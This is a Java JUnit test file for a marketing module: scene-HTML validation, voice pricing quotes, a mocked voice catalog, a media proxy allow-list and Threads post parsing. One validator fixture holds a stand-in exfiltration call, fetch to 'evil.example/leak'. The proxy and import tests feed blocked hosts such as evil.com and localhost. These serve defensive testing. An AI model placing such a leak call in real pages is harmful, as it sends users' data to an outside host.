package com.example.myapp.features.marketing;

import com.example.myapp.features.gateway.AiCapability;
import com.example.myapp.features.gateway.AiDispatchGroup;
import com.example.myapp.features.gateway.AiModel;
import com.example.myapp.features.gateway.AiModelPricing;
import com.example.myapp.features.gateway.AiModelPricingRepository;
import com.example.myapp.features.gateway.AiModelRepository;
import com.example.myapp.features.gateway.AiCapabilityRepository;
import com.example.myapp.features.gateway.AiUpstreamEndpoint;
import com.example.myapp.features.gateway.AiUpstreamEndpointRepository;
import com.example.myapp.features.generator.AiJobPollingScheduler;
import com.example.myapp.features.generator.AiJobService;
import com.example.myapp.features.generator.FfmpegMediaService;
import com.example.myapp.features.marketing.dto.ThreadPostDto;
import com.example.myapp.features.marketing.dto.VoiceCatalogDto;
import com.example.myapp.features.marketing.dto.VoiceQuoteRequest;
import com.example.myapp.features.marketing.dto.VoiceQuoteResponse;
import com.example.myapp.features.wallet.WalletService;
import com.fasterxml.jackson.databind.ObjectMapper;
import org.junit.jupiter.api.Test;
import org.springframework.http.HttpMethod;
import org.springframework.http.HttpStatus;
import org.springframework.http.MediaType;
import org.springframework.test.web.client.MockRestServiceServer;
import org.springframework.web.client.RestTemplate;

import java.math.BigDecimal;
import java.util.Collections;
import java.util.List;

import static org.junit.jupiter.api.Assertions.*;
import static org.mockito.Mockito.mock;
import static org.mockito.Mockito.when;

class MarketingFeaturesTest {

    @Test
    void styleSceneValidator_rejectsExternalUrlAndRandomAndPassesCleanScene() {
        StyleSceneValidator validator = new StyleSceneValidator();

        String badHtml = """
                <!DOCTYPE html><html><head>
                <script src="/scene-runtime/scene.js"></script>
                </head><body>
                <div id="root" data-width="1080" data-height="1920" data-duration="8"></div>
                <script>
                  fetch("https://evil.example/leak");
                  const r = Math.random();
                  window.VideoScene.define({ duration: 8, fps: 30, render(t) {} });
                </script></body></html>
                """;
        StyleSceneValidator.ValidationResult badRes = validator.validate(badHtml);
        assertFalse(badRes.valid());
        assertTrue(badRes.violations().stream().anyMatch(v -> v.contains("Math.random")));
        assertTrue(badRes.violations().stream().anyMatch(v -> v.contains("fetch()")));
        assertTrue(badRes.violations().stream().anyMatch(v -> v.contains("evil.example")));

        String goodHtml = """
                <!DOCTYPE html><html><head>
                <link rel="stylesheet" href="/scene-runtime/fonts.css" />
                <script src="/scene-runtime/scene.js"></script>
                <script src="/scene-runtime/vendor/gsap.min.js"></script>
                </head><body>
                <div id="root" data-duration="8" data-width="1080" data-height="1920" data-composition-id="main">
                  <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 100"></svg>
                </div>
                <script>
                  var rand = window.VideoScene.rng(42);
                  window.VideoScene.define({ duration: 8, fps: 30, render: function(t) {} });
                </script></body></html>
                """;
        StyleSceneValidator.ValidationResult okRes = validator.validate(goodHtml);
        assertTrue(okRes.valid(), () -> "Expected valid HTML but got: " + okRes.violations());
    }

    @Test
    void shortVideoVoiceService_calculatesFreeAndPaidQuotesCorrectly() {
        AiModelRepository modelRepo = mock(AiModelRepository.class);
        AiCapabilityRepository capRepo = mock(AiCapabilityRepository.class);
        AiModelPricingRepository pricingRepo = mock(AiModelPricingRepository.class);
        AiUpstreamEndpointRepository endpointRepo = mock(AiUpstreamEndpointRepository.class);
        AiJobService jobService = mock(AiJobService.class);
        AiJobPollingScheduler pollingScheduler = mock(AiJobPollingScheduler.class);
        FfmpegMediaService ffmpeg = mock(FfmpegMediaService.class);
        WalletService walletService = mock(WalletService.class);

        when(modelRepo.findByServiceTypeAndIsActiveTrueOrderByDisplayOrderAsc("VOICE")).thenReturn(List.of(
                AiModel.builder().id("elevenlabs/multilingual-v2").name("ElevenLabs v2").provider("elevenlabs").isActive(true).build()
        ));
        when(pricingRepo.findByModelId("elevenlabs/multilingual-v2")).thenReturn(List.of(
                AiModelPricing.builder().priceUnit("PER_1K_CHARS").sellPrice(new BigDecimal("1000.00")).build()
        ));

        ShortVideoVoiceService service = new ShortVideoVoiceService(
                modelRepo,
                capRepo,
                pricingRepo,
                endpointRepo,
                jobService,
                pollingScheduler,
                ffmpeg,
                walletService,
                new RestTemplate(),
                new ObjectMapper()
        );

        VoiceCatalogDto catalog = service.getCatalog();
        assertTrue(catalog.isReady());
        assertEquals(3, catalog.getProviders().size());

        VoiceQuoteResponse freeQuote = service.calculateQuote(VoiceQuoteRequest.builder()
                .provider("leonix-free")
                .modelId("Leonix Free")
                .exportSrt(true)
                .segments(List.of("Xin chào các bạn!", "Đây là video thử nghiệm."))
                .build());
        assertEquals(0, freeQuote.getTotalCredits().compareTo(BigDecimal.ZERO));

        VoiceQuoteResponse paidQuote = service.calculateQuote(VoiceQuoteRequest.builder()
                .provider("elevenlabs")
                .modelId("elevenlabs/multilingual-v2")
                .exportSrt(true)
                .segments(List.of("1234567890", "1234567890"))
                .build());
        assertEquals(20, paidQuote.getTotalCharacters());
        assertTrue(paidQuote.isIncludesCaptionsSurcharge());
        // Each segment: ceil(10 * 1.0 * 1.15) = 12 -> sum = 24
        assertEquals(new BigDecimal("24.00"), paidQuote.getTotalCredits());
    }

    @Test
    void shortVideoVoiceService_fetchesLiveVoicesFromConfiguredJencaVoiceNode() {
        AiModelRepository modelRepo = mock(AiModelRepository.class);
        AiCapabilityRepository capRepo = mock(AiCapabilityRepository.class);
        AiModelPricingRepository pricingRepo = mock(AiModelPricingRepository.class);
        AiUpstreamEndpointRepository endpointRepo = mock(AiUpstreamEndpointRepository.class);
        AiJobService jobService = mock(AiJobService.class);
        AiJobPollingScheduler pollingScheduler = mock(AiJobPollingScheduler.class);
        FfmpegMediaService ffmpeg = mock(FfmpegMediaService.class);
        WalletService walletService = mock(WalletService.class);

        RestTemplate restTemplate = new RestTemplate();
        MockRestServiceServer mockServer = MockRestServiceServer.createServer(restTemplate);

        AiDispatchGroup dg = AiDispatchGroup.builder().id(9L).groupCode("dg-jenca-voice").name("Jenca Voice").build();
        AiModel voiceModel = AiModel.builder().id("elevenlabs/multilingual-v2").name("ElevenLabs v2").provider("elevenlabs").serviceType("VOICE").isActive(true).build();
        AiCapability cap = AiCapability.builder().id(12L).model(voiceModel).capabilityCode("tts").dispatchGroup(dg).isActive(true).build();
        AiUpstreamEndpoint ep = AiUpstreamEndpoint.builder()
                .id(31L)
                .dispatchGroup(dg)
                .name("Jenca Voice Node")
                .endpointUrl("https://api.jencastudio.com/v1/voice/tts")
                .pollingUrlTemplate("https://api.jencastudio.com/v1/voice/tts/{task_id}")
                .apiKeyEncrypted("jenca_sk_test")
                .isActive(true)
                .build();

        when(modelRepo.findByServiceTypeAndIsActiveTrueOrderByDisplayOrderAsc("VOICE")).thenReturn(List.of(voiceModel));
        when(capRepo.findByModelIdAndIsActiveTrue("elevenlabs/multilingual-v2")).thenReturn(List.of(cap));
        when(endpointRepo.findByDispatchGroupIdAndIsActiveTrueOrderByPriorityAsc(9L)).thenReturn(List.of(ep));

        mockServer.expect(org.springframework.test.web.client.match.MockRestRequestMatchers.requestTo(
                        "https://api.jencastudio.com/v1/voice/voices?provider=elevenlabs&all=0&page=0&page_size=20&search=mai"))
                .andExpect(org.springframework.test.web.client.match.MockRestRequestMatchers.method(HttpMethod.GET))
                .andExpect(org.springframework.test.web.client.match.MockRestRequestMatchers.header("Authorization", "Bearer jenca_sk_test"))
                .andRespond(org.springframework.test.web.client.response.MockRestResponseCreators.withSuccess("""
                        {
                          "provider": "elevenlabs",
                          "voices": [
                            { "voice_id": "VOICE_MAI_01", "name": "Mai Phương", "language": "vi", "gender": "Female", "category": "Narration" }
                          ],
                          "hasMore": false,
                          "total": 1,
                          "page": 0,
                          "pageSize": 20
                        }
                        """, MediaType.APPLICATION_JSON));

        ShortVideoVoiceService service = new ShortVideoVoiceService(
                modelRepo, capRepo, pricingRepo, endpointRepo, jobService, pollingScheduler,
                ffmpeg, walletService, restTemplate, new ObjectMapper()
        );

        VoiceCatalogDto.VoiceListResponse resp = service.listVoices("elevenlabs", false, 0, 20, "mai");
        mockServer.verify();
        assertEquals("upstream", resp.getSource());
        assertEquals(1, resp.getVoices().size());
        assertEquals("VOICE_MAI_01", resp.getVoices().get(0).getId());
        assertEquals("Mai Phương", resp.getVoices().get(0).getName());
    }

    @Test
    void marketingMediaProxy_blocksUntrustedNonPexelsHosts() {
        MarketingConfigService cfg = mock(MarketingConfigService.class);
        MarketingMediaService mediaService = new MarketingMediaService(cfg, new RestTemplate());

        assertEquals(HttpStatus.FORBIDDEN, mediaService.proxyAllowedMedia("https://127.0.0.1/test.mp4").getStatusCode());
        assertEquals(HttpStatus.FORBIDDEN, mediaService.proxyAllowedMedia("https://evil.com/video.mp4").getStatusCode());
        assertEquals(HttpStatus.FORBIDDEN, mediaService.proxyAllowedMedia("http://videos.pexels.com/test.mp4").getStatusCode());
        assertTrue(MarketingMediaService.isAllowedProxyHost("videos.pexels.com"));
        assertFalse(MarketingMediaService.isAllowedProxyHost("notpexels.com"));
    }

    @Test
    void threadImportService_rejectsNonThreadsUrls() {
        ThreadImportService threadService = new ThreadImportService(
                new RestTemplate(),
                mock(com.example.myapp.features.generator.JobMediaService.class),
                mock(MarketingConfigService.class),
                mock(WorkspaceRunService.class),
                mock(MarketingLlmHelper.class),
                mock(FfmpegMediaService.class)
        );
        assertThrows(IllegalArgumentException.class, () -> threadService.importPublicThread("https://evil.com/@user/post/1"));
        assertThrows(IllegalArgumentException.class, () -> threadService.importPublicThread("http://localhost:8080/test"));
    }

    @Test
    void parseThreadsHtml_extractsMultilineTextRepostsQuotesSharesAndDirectRepliesIgnoringRelated() {
        ThreadImportService threadService = new ThreadImportService(
                new RestTemplate(),
                mock(com.example.myapp.features.generator.JobMediaService.class),
                mock(MarketingConfigService.class),
                mock(WorkspaceRunService.class),
                mock(MarketingLlmHelper.class),
                mock(FfmpegMediaService.class)
        );

        String sampleHtml = """
                <html><head>
                <meta content="Truncated OG" property="og:description" />
                </head><body>
                <script type="application/json" data-sjs>
                {"require":[["RelayPrefetchedStreamCache","next",[],["adp_BarcelonaPostPageTargetQueryRelayPreloader_1",{"__bbox":{"result":{"data":{"media":{"pk":"1001","user":{"username":"zuck"},"caption":{"text":"Dòng 1: Chia sẻ nhanh\\n\\n- Ý chính 1\\n- Ý chính 2"},"like_count":4291,"text_post_app_info":{"direct_reply_count":443,"repost_count":166,"quote_count":36,"reshare_count":97}}}}}}]]]}
                </script>
                <script type="application/json" data-sjs>
                {"require":[["RelayPrefetchedStreamCache","next",[],["adp_BarcelonaLoggedOutRelatedPostsWWWQueryRelayPreloader_2",{"__bbox":{"result":{"data":{"relatedPosts":{"threads":[{"thread_items":[{"post":{"pk":"9999","user":{"username":"unrelated_spam"},"caption":{"text":"Spam unrelated post"},"like_count":1,"text_post_app_info":{"direct_reply_count":0,"repost_count":0,"quote_count":0}}}]}]}}}}}]]]}
                </script>
                <script type="application/json" data-sjs>
                {"require":[["RelayPrefetchedStreamCache","next",[],["adp_BarcelonaPostPageDownwardQueryRelayPreloader_3",{"__bbox":{"result":{"data":{"media":{"text_post_app_info":{"direct_replies":{"edges":[{"node":{"posts":{"edges":[{"node":{"pk":"2001","user":{"username":"alice_vn"},"caption":{"text":"Quá hay luôn!"},"like_count":52,"text_post_app_info":{"direct_reply_count":3,"repost_count":11,"quote_count":2,"reshare_count":5}}}]}}}]}}}}}}}]]]}
                </script>
                </body></html>
                """;

        ThreadPostDto dto = threadService.parseThreadsHtml(
                sampleHtml,
                "https://www.threads.com/@zuck/post/Dgps-VkkfXs",
                "zuck",
                Collections.emptyList()
        );

        assertEquals("zuck", dto.getPost().getUsername());
        assertEquals("Dòng 1: Chia sẻ nhanh\n\n- Ý chính 1\n- Ý chính 2", dto.getPost().getText());
        assertEquals(4291, dto.getPost().getLikes());
        assertEquals(443, dto.getPost().getRepliesCount());
        assertEquals(166, dto.getPost().getReposts());
        assertEquals(36, dto.getPost().getQuotes());
        assertEquals(97, dto.getPost().getShares());

        assertEquals(1, dto.getReplies().size());
        assertEquals("alice_vn", dto.getReplies().get(0).getUsername());
        assertEquals("Quá hay luôn!", dto.getReplies().get(0).getText());
        assertEquals(52, dto.getReplies().get(0).getLikes());
        assertEquals(11, dto.getReplies().get(0).getReposts());
        assertEquals(2, dto.getReplies().get(0).getQuotes());
        assertEquals(5, dto.getReplies().get(0).getShares());
    }
}
